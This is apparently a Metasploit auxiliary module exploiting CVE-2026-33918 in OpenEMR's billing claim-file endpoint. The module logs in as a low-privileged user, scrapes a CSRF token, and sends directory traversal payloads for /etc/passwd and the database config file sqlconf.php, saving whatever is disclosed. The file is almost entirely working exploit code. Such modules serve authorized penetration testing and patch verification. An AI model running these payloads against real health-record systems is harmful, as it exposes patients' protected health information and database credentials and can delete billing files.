##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.3 Billing Claim File Authorization Bypass (CVE-2026-33918)',
        'Description' => %q{
          OpenEMR is a free and open source electronic health records and medical
          practice management application. Prior to version 8.0.0.3, the billing
          file-download endpoint interface/billing/get_claim_file.php only verifies
          that the caller has a valid session and a valid CSRF token, but does not
          enforce any ACL permission check. This allows any authenticated OpenEMR
          user -- regardless of whether they hold billing privileges -- to download
          (and permanently delete) electronic claim batch files containing protected
          health information (PHI). Because the requested file name is used without
          sanitization, the same missing-authorization flaw also permits retrieval of
          arbitrary files readable by the web server via directory traversal. Version
          8.0.0.3 patches the issue by adding an ACL check. This module authenticates
          as a low-privileged (non-billing) user and retrieves a file through the
          endpoint to confirm the authorization bypass.
        },
        'Author' => [
          'Rezwanul Haque', # research / PoC
          'AMENDER'         # Metasploit module
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-33918']
        ],
        'DisclosureDate' => 'Mar 26, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(80),
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username (any authenticated low-privileged user)', 'lowpriv']),
        OptString.new('PASSWORD', [true, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptString.new('TARGETFILE', [true, 'Name of a claim batch file to download from the edi directory', 'AMNDR33918.txt'])
      ]
    )
  end

  # Fetch a session-wide csrf_token_form from a page any authenticated user can
  # reach. Best effort: get_claim_file.php validates the token when supplied, but
  # the download is still attempted without one if none can be scraped.
  def fetch_csrf_token(cookies)
    sources = [
      normalize_uri(target_uri.path, 'interface', 'main', 'finder', 'dynamic_finder.php'),
      normalize_uri(target_uri.path, 'interface', 'main', 'tabs', 'main.php'),
      normalize_uri(target_uri.path, 'interface', 'main', 'main_info.php'),
      normalize_uri(target_uri.path, 'interface', 'new', 'new.php')
    ]

    sources.each do |uri|
      res = send_request_cgi(
        'method' => 'GET',
        'uri' => uri,
        'cookie' => cookies,
        'vars_get' => { 'site' => datastore['SITE'] }
      )
      next unless res && res.body

      if res.body =~ /name=["']csrf_token_form["'][^>]*value=["']([^"']+)["']/im
        return Regexp.last_match(1)
      end

      if res.body =~ /value=["']([^"']+)["'][^>]*name=["']csrf_token_form["']/im
        return Regexp.last_match(1)
      end

      if res.body =~ /csrf_token_js\s*=\s*["']([^"']+)["']/im
        return Regexp.last_match(1)
      end
    end

    nil
  end

  # Seed the PHP session, authenticate, and finalize the two-phase login.
  # Returns the threaded cookie string on success, nil on failure.
  def authenticate
    # (a) Seed the PHP session
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login_screen.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )

    unless res
      print_error('No response seeding the login session')
      return nil
    end

    cookies = res.get_cookies

    # (b) POST the login
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response to the login request')
      return nil
    end

    location = res.headers['Location'].to_s
    body = res.body.to_s

    if location =~ /login_screen\.php/i || location =~ /error=1/i ||
       body =~ /There was a problem with your login/i
      print_error("Authentication failed for user '#{datastore['USERNAME']}' (bad credentials or site)")
      return nil
    end

    unless [200, 301, 302, 303].include?(res.code)
      print_error("Unexpected login response code: #{res.code}")
      return nil
    end

    # Session id rotates after login
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.nil? || new_cookies.empty?

    # (c) Two-phase login: follow the token_main redirect to finalize the session
    if location =~ /token_main/i
      final_uri =
        if location =~ %r{^https?://}i
          URI(location).request_uri
        elsif location.start_with?('/')
          location
        else
          normalize_uri(target_uri.path, 'interface', 'main', location)
        end

      res = send_request_cgi(
        'method' => 'GET',
        'uri' => final_uri,
        'cookie' => cookies
      )

      if res
        new_cookies = res.get_cookies
        cookies = new_cookies unless new_cookies.nil? || new_cookies.empty?
      end
    end

    print_good("Authenticated as low-privileged user '#{datastore['USERNAME']}'")
    cookies
  end

  def download(cookies, csrf, file_param, value)
    vars = { 'site' => datastore['SITE'], file_param => value }
    vars['csrf_token_form'] = csrf unless csrf.nil? || csrf.empty?

    send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'billing', 'get_claim_file.php'),
      'cookie' => cookies,
      'vars_get' => vars
    )
  end

  def fail_markers
    [
      'Not authorized',
      'Access denied',
      'login_screen.php',
      'unauthorized',
      'You are not authorized',
      'Site ID is missing',
      'session timeout',
      'csrf',
      'authentication error'
    ]
  end

  # Probes paired with a signature that proves the response really disclosed the
  # named file (so arbitrary HTML / an empty body never counts as a hit). The
  # missing-ACL flaw uses the supplied name unsanitized, so a traversal to a
  # web-server-readable file confirms the bypass with a deterministic signature
  # and needs no pre-seeded claim file. The TARGETFILE (a plain-text claim file
  # seeded in the edi directory) is tried as well, matched as any non-HTML body.
  def probes
    [
      ['/etc/passwd (traversal)', '../../../../../../../../../../etc/passwd', /root:[^\n]*:0:0:/, '/etc/passwd'],
      ['/etc/passwd (naive-strip traversal)', '....//....//....//....//....//....//etc/passwd', /root:[^\n]*:0:0:/, '/etc/passwd'],
      ['site sqlconf.php (traversal)', '../../sqlconf.php', /\$sqlconf|<\?php/, 'sqlconf.php'],
      ["claim file '#{datastore['TARGETFILE']}'", datastore['TARGETFILE'], /\S/, datastore['TARGETFILE']]
    ]
  end

  def run
    cookies = authenticate
    return unless cookies

    csrf = fetch_csrf_token(cookies)
    if csrf.nil? || csrf.empty?
      vprint_warning('Could not pre-extract csrf_token_form; attempting download without one')
      csrf = ''
    else
      vprint_status("Obtained CSRF token: #{csrf}")
    end

    # The vulnerable endpoint selects the file by name. The parameter name has
    # varied across builds; try the documented candidates against each probe and
    # keep the first response that actually discloses the expected file content
    # (HTTP 200, non-empty, no authz/login/CSRF fail markers, signature matches).
    hit = nil
    probes.each do |label, value, sig, loot_name|
      %w[key file name].each do |param|
        res = download(cookies, csrf, param, value)
        next unless res
        next unless res.code == 200

        body = res.body.to_s
        next if body.strip.empty?
        next if fail_markers.any? { |m| body.downcase.include?(m.downcase) }

        # For the claim-file probe, reject obvious HTML pages so a benign 200
        # response (a framework page) can never be mistaken for a file.
        next if sig == /\S/ && body =~ /<!doctype html|<html[\s>]/i
        next unless body =~ sig

        hit = { param: param, label: label, body: body, loot_name: loot_name }
        break
      end
      break if hit
    end

    if hit.nil?
      print_error("No file disclosed via get_claim_file.php for user '#{datastore['USERNAME']}' -- target may be patched (ACL enforced) or endpoint unreachable")
      return
    end

    body = hit[:body]
    print_good("Authorization bypass confirmed: non-billing user '#{datastore['USERNAME']}' disclosed #{hit[:label]} via get_claim_file.php parameter '#{hit[:param]}' (#{body.bytesize} bytes, no ACL check)")
    print_status('--- disclosed file content (first 512 bytes) ---')
    print_line(body[0, 512])
    print_status('------------------------------------------------')

    path = store_loot(
      'openemr.claim_file',
      'application/octet-stream',
      rhost,
      body,
      hit[:loot_name],
      "File disclosed via OpenEMR CVE-2026-33918 authorization bypass (#{hit[:loot_name]})"
    )
    print_good("Disclosed file saved to: #{path}")

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: 'OpenEMR Billing Claim File Authorization Bypass (CVE-2026-33918)',
      refs: references,
      info: "Disclosed #{hit[:loot_name]} as low-privileged user '#{datastore['USERNAME']}' via get_claim_file.php (no ACL check)"
    )
  end
end
